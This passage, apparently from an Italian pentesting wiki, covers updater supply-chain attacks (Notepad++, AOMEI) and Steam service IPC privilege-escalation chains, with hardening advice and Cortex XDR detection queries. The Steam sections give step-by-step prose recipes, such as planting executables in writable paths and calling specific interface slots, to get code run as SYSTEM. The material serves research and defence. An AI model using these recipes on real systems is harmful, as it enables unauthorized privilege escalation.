Tra giugno e dicembre 2025, gli aggressori che avevano compromesso l'infrastruttura di hosting alla base del flusso di aggiornamento di Notepad++ hanno fornito selettivamente manifesti dannosi a vittime selezionate. I vecchi programmi di aggiornamento basati su WinGUp non verificavano completamente l'autenticità degli aggiornamenti, quindi una risposta XML malevola poteva reindirizzare i client a URL controllati dagli aggressori. Poiché il client accettava contenuti HTTPS senza verificare sia una catena di certificati attendibile sia una firma PE valida sull'installer scaricato, le vittime scaricavano ed eseguivano un `update.exe` NSIS trojanizzato.<sup>[[12]](#references)[[13]](#references)</sup>

Flusso operativo (non è necessario alcun exploit locale):
1. **Intercettazione dell'infrastruttura**: compromettere il CDN o l'hosting e rispondere alle verifiche degli aggiornamenti con metadati controllati dagli aggressori che rimandano a un URL di download dannoso.
2. **NSIS trojanizzato**: l'installer scarica ed esegue un payload e sfrutta due catene di esecuzione:
   - **Binario firmato fornito dall'attaccante e sideloading**: includere il binario firmato di Bitdefender `BluetoothService.exe` e inserire un `log.dll` dannoso nel relativo percorso di ricerca. Quando viene eseguito, il binario firmato carica tramite sideload `log.dll`; questa decritta e carica in modo riflessivo la backdoor Chrysalis (protetta da Warbird e con hashing delle API per ostacolare il rilevamento statico).
   - **Iniezione di shellcode tramite script**: NSIS esegue uno script Lua compilato che usa le API Win32 (ad esempio, `EnumWindowStationsW`) per iniettare shellcode e predisporre Cobalt Strike Beacon.<sup>[[12]](#references)</sup>

Indicazioni per il rafforzamento e il rilevamento di qualsiasi programma di aggiornamento automatico:
- Imponi la **verifica del certificato e della firma** dell'installer scaricato (fissa il certificato del firmatario del fornitore, rifiuta CN o catene non corrispondenti) e firma anche il manifesto di aggiornamento (ad esempio, con XMLDSig). Blocca i reindirizzamenti controllati dal manifesto se non sono convalidati.
- Considera il **sideloading di binari firmati forniti dall'attaccante** come un indicatore di rilevamento successivo al download: genera un avviso quando un EXE firmato del fornitore carica una DLL da un percorso esterno a quello di installazione canonico (ad esempio, Bitdefender che carica `log.dll` da Temp/Downloads) e quando un programma di aggiornamento deposita o esegue installer da una cartella temporanea con firme non appartenenti al fornitore.
- Monitora gli **indicatori specifici del malware** osservati in questa catena (utili come indicatori generici): mutex `Global\Jdhfv_1.0.1`, scritture anomale di `gup.exe` in `%TEMP%` e fasi di iniezione di shellcode pilotate da Lua.
- Notepad++ ha risposto rafforzando WinGUp nella versione 8.8.9 e successive: l'XML restituito è ora firmato (XMLDSig) e le versioni più recenti verificano il certificato e la firma dell'installer scaricato, invece di fidarsi soltanto del trasporto.<sup>[[13]](#references)</sup>

<details>
<summary>Cortex XDR XQL – sideloading di EXE firmati da Bitdefender <code>log.dll</code> (T1574.001)</summary>

```sql
// Identifies Bitdefender-signed processes loading log.dll outside vendor paths
config case_sensitive = false
| dataset = xdr_data
| fields actor_process_signature_vendor, actor_process_signature_product, action_module_path, actor_process_image_path, actor_process_image_sha256, agent_os_type, event_type, event_id, agent_hostname, _time, actor_process_image_name
| filter event_type = ENUM.LOAD_IMAGE and agent_os_type = ENUM.AGENT_OS_WINDOWS
| filter actor_process_signature_vendor contains "Bitdefender SRL" and action_module_path contains "log.dll"
| filter actor_process_image_path not contains "Program Files\\Bitdefender"
| filter not actor_process_image_name in ("eps.rmm64.exe", "downloader.exe", "installer.exe", "epconsole.exe", "EPHost.exe", "epintegrationservice.exe", "EPPowerConsole.exe", "epprotectedservice.exe", "DiscoverySrv.exe", "epsecurityservice.exe", "EPSecurityService.exe", "epupdateservice.exe", "testinitsigs.exe", "EPHost.Integrity.exe", "WatchDog.exe", "ProductAgentService.exe", "EPLowPrivilegeWorker.exe", "Product.Configuration.Tool.exe", "eps.rmm.exe")
```

</details>

<details>
<summary>Cortex XDR XQL – <code>gup.exe</code> avvio di un programma di installazione diverso da Notepad++</summary>

```sql
config case_sensitive = false
| dataset = xdr_data
| filter event_type = ENUM.PROCESS and event_sub_type = ENUM.PROCESS_START and _product = "XDR agent" and _vendor = "PANW"
| filter lowercase(actor_process_image_name) = "gup.exe" and actor_process_signature_status not in (null, ENUM.UNSUPPORTED, ENUM.FAILED_TO_OBTAIN ) and action_process_signature_status not in (null, ENUM.UNSUPPORTED, ENUM.FAILED_TO_OBTAIN )
| filter lowercase(action_process_image_name) ~= "(npp[\.\d]+?installer)"
| filter action_process_signature_status != ENUM.SIGNED or lowercase(action_process_signature_vendor) != "notepad++"
```

</details>

Questi schemi si applicano a qualsiasi programma di aggiornamento che accetti manifest non firmati o non verifichi l’identità del firmatario del programma di installazione: dirottamento della rete + programma di installazione malevolo + sideloading firmato dall’attaccante consentono l’esecuzione di codice remoto sotto la copertura di aggiornamenti «attendibili».

### <span class="translation-source-anchor" id="notification-configuration-as-a-second-update-trigger"></span>Configurazione delle notifiche come secondo trigger di aggiornamento

Un programma di aggiornamento può usare configurazioni remote separate per **predisporre il contenuto e avviarne l’esecuzione**. Ciò richiede il controllo delle configurazioni o delle relative risposte; i report non specificano come sia stato ottenuto l’accesso all’origine. Nel caso AOMEI, `down_html.ini` selezionava un URL di archivio, una versione (`thrid`) e un MD5 (`Val`); l’attaccante ha aumentato la versione e modificato insieme l’URL e il checksum corrispondente. Si tratta del [errore nel confine di fiducia dei metadati](#2-hijacking-the-update-channel-to-run-code-as-system) descritto sopra. Il percorso di esecuzione aggiuntivo era `Notifycfg.ini`: indicava a `ABNotify.exe` di caricare un file `upgrade-now.html` estratto tramite un URL locale `file:///` in una WebView. La pagina eseguiva automaticamente la navigazione verso un eseguibile nella stessa cartella, che la WebView passava alla shell di sistema. Il processo figlio ereditava i privilegi del programma di notifica; ciò non lo elevava automaticamente a SYSTEM.<sup>[[17]](#references)[[18]](#references)</sup>

Google ha inoltre segnalato un `Notifycfg.ini` manomesso, contenente più di 35.000 sezioni fittizie ripetute che aggiravano il normale controllo della versione di questo client. Il report non dimostra un aggiramento generico del parser. L’attaccante ripristinava i file remoti dopo intervalli di cinque-dieci minuti, quindi solo i client che effettuavano il polling durante tali intervalli ricevevano la configurazione modificata. Questo canale di notifica veicolava anche un’esca distinta di [coercizione WebDAV/NTLM](../ntlm/places-to-steal-ntlm-creds.md#remote-notification-uris-for-webdav-ntlm-coercion) che non richiedeva l’esecuzione dell’archivio.<sup>[[18]](#references)</sup>

---
## <span class="translation-source-anchor" id="shared-memory-bootstrap-into-privileged-service-ipc"></span>Bootstrap tramite memoria condivisa nell’IPC di un servizio privilegiato

Non fermarti all’enumerazione delle named pipe. Un broker SYSTEM può esporre un **mapping di file** con nome e autorizzazioni permissive per configurare la connessione, quindi duplicare handle di pipe anonime nel processo richiedente. Nel design di Steam sottoposto a test, `Global\SteamClientService_SharedMemFile` e `Global\SteamClientService_SharedMemLock` coordinano l’handshake tra PID del client ed evento; il servizio restituisce due handle di pipe e le richieste successive, precedute dalla lunghezza, usano `RunInterface` (`0x01`). La DACL del mapping consentiva l’accesso ai client di qualsiasi livello di integrità. L’oggetto interno `CSteamServiceWin32` in `steamclient64.dll` forniva un client pratico: individuare il globale specifico della build, chiamare lo slot 0 della vtable `Connect`, quindi usare le mappe delle interfacce anziché reimplementare l’handshake. Raggiungere l’IPC è solo un prerequisito; la decisione di fiducia del gestore privilegiato determina se si verifica un’escalation. <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="signed-manifest-expands-into-a-stale-executable-allowlist"></span>Un manifest firmato espande una allowlist obsoleta di eseguibili

`IClientInstallUtils::AddInstallScriptToWhiteList` (slot 21) verifica le `kvsignatures` di un VDF firmato, ma registra il **percorso dell’eseguibile espanso**, non un’identità immutabile del file. Con una voce firmata `Run Process` come `%INSTALLDIR%\Binaries\Prerequisites\vcredist_x86_vs2008sp1.exe`, fornisci un `%INSTALLDIR%` scrivibile dall’utente. Inserisci un eseguibile sostitutivo in quel percorso espanso esatto, quindi chiama `RunInstallScript` (slot 22) con un VDF non firmato il cui `Process 1` indica il percorso presente nell’allowlist. La voce persiste dopo l'esecuzione dello script firmato fino al riavvio del servizio; nell'implementazione segnalata non viene effettuata alcuna nuova convalida del file prima dell'avvio come SYSTEM. Fai corrispondere il nome del file inserito alla voce firmata effettiva, non soltanto alla categoria di prerequisito. <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="module-manager-child-process-bypasses-the-direct-load-signature-check"></span>Il processo figlio del gestore dei moduli aggira il controllo della firma per il caricamento diretto

`IClientModuleManager::LoadModule` (slot 0) accetta i byte del modulo quando l'ID fornito corrisponde al relativo CRC32. `CallFunctionAsync` (slot 3) con `flags & 8` seleziona un ramo con **processo figlio** , anziché il ramo di caricamento riflessivo diretto che verifica una firma Valve. Il servizio scrive `legacycompat\servicecall_<CRC>.dll` e avvia `legacycompat\steamservice.exe /runfunc ...` dalla directory di installazione. Se la directory è scrivibile dall'utente, inserisci un eseguibile nel percorso indicato e carica un modulo usa e getta con CRC corrispondente, quindi chiama il metodo asincrono con il bit 3 impostato. Nella build segnalata, l'eseguibile figlio e la DLL scritta su disco non erano autenticati. Il modulo non deve essere di per sé un payload funzionante: è l'eseguibile figlio sostituito a essere eseguito come SYSTEM. <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="catalog-member-checks-before-privileged-driver-installation"></span>Controlli sui membri del catalogo prima dell'installazione di driver con privilegi elevati

Per un broker di installazione dei driver, verifica se la convalida del catalogo è vincolata all'**esatto INF passato al programma di installazione**. Nel percorso segnalato `InstallVrLinkDongleDriver`, `WinVerifyTrust` convalida un catalogo e `CryptCATAdminCalcHashFromFileHandle` cerca *almeno un* file corrispondente in una directory fornita dal chiamante, ma il servizio esegue poi `pnputil /add-driver ... /install` su `netrtwlanuval.inf` senza verificare che questo INF sia il membro previsto del catalogo. È accettata una directory piatta o specifica per l'architettura. Di conseguenza, un catalogo firmato con un qualsiasi membro corrispondente nella directory può superare il controllo debole del servizio, anche se l'INF passato al programma di installazione con privilegi elevati è diverso. Non presumere che questo, da solo, aggiri i criteri di Windows per la firma dei driver: l'installazione riuscita dipende dal pacchetto sostitutivo e dai criteri dell'host. <sup>[[19]](#references)[[20]](#references)</sup>

Il servizio rilascia gli handle di convalida prima che `pnputil` apra l'INF, lasciando una [finestra TOCTOU](#1-toctou-inside-updater-copyexecute-paths-msi-center-cmd_autoupdatesdk) con un punto di installazione del driver, anziché con un aggiornamento eseguibile. Un oplock può consentire di temporizzare una sostituzione tra il controllo e l'apertura da parte del programma di installazione. La stessa IPC espone anche l'[inoltro dell'input sul desktop protetto](../authentication-credentials-uac-and-efs/uac-user-account-control.md#secure-desktop-input-forwarded-through-a-writable-shared-memory-ring), con prerequisiti di consenso separati. <sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti
- [1] [Avviso – Netskope Client per Windows – Escalation dei privilegi locali tramite server malevolo (CVE-2025-0309)](https://blog.amberwolf.com/blog/2025/august/advisory---netskope-client-for-windows---local-privilege-escalation-via-rogue-server/)
- [2] [Avviso di sicurezza Netskope NSKPSA-2025-002](https://www.netskope.com/resources/netskope-resources/netskope-security-advisory-nskpsa-2025-002)
- [3] [NachoVPN – plugin Netskope](https://github.com/AmberWolfCyber/NachoVPN)
- [4] [UpSkope – client/exploit IPC Netskope](https://github.com/AmberWolfCyber/UpSkope)
- [5] [NVD – CVE-2025-0309](https://nvd.nist.gov/vuln/detail/CVE-2025-0309)
- [6] [SensePost – Violazione di ASUS DriverHub, MSI Center, Acer Control Centre e Razer Synapse 4](https://sensepost.com/blog/2025/pwning-asus-driverhub-msi-center-acer-control-centre-and-razer-synapse-4/)
- [7] [0xdf – HTB: NanoCorp](https://0xdf.gitlab.io/2026/06/20/htb-nanocorp.html)
- [8] [SEC Consult – Escalatione dei privilegi locali tramite file scrivibili nell’agente Checkmk](https://sec-consult.com/vulnerability-lab/advisory/local-privilege-escalation-via-writable-files-in-checkmk-agent/)
- [9] [Checkmk Werk #16361 – Escalatione dei privilegi nell’agente Windows](https://checkmk.com/werk/16361)
- [10] [sensepost/bloatware-pwn PoC](https://github.com/sensepost/bloatware-pwn)
- [11] [CyberArk PipeViewer](https://github.com/cyberark/PipeViewer)
- [12] [Unit 42 – Attori sponsorizzati da uno Stato sfruttano la catena di approvvigionamento di Notepad++](https://unit42.paloaltonetworks.com/notepad-infrastructure-compromise/)
- [13] [Notepad++ – aggiornamento sull’incidente di compromissione dell’infrastruttura](https://notepad-plus-plus.org/news/hijacked-incident-info-update/)
- [14] [AmberWolf – Come aggirare la correzione per CVE-2025-0309 in Netskope Client per Windows](https://blog.amberwolf.com/blog/2026/march/patch-bypass---netskope-client-for-windows---local-privilege-escalation-via-rogue-server/)
- [15] [Atredis – Individuazione di vulnerabilità di escalation dei privilegi in Lenovo Vantage](https://www.atredis.com/blog/2025/7/7/uncovering-privilege-escalation-bugs-in-lenovo-vantage)
- [16] [Quarkslab – MyReport Updater: da gRPC a SYSTEM](https://blog.quarkslab.com/myreport-updater-from-grpc-to-system.html)
- [17] [ManageEngine Threat Analysis Lab – Compromissione della catena di approvvigionamento di AOMEI Backupper](https://www.manageengine.com/threat-analysis-lab/aomei-backupper-supply-chain-compromise.html)
- [18] [Google Threat Intelligence Group e Mandiant – Indagine sulla manomissione temporanea della catena di approvvigionamento](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
- [19] [Atredis – Azionare la valvola](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [20] [Atredis – Azionare la valvola: PoC](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
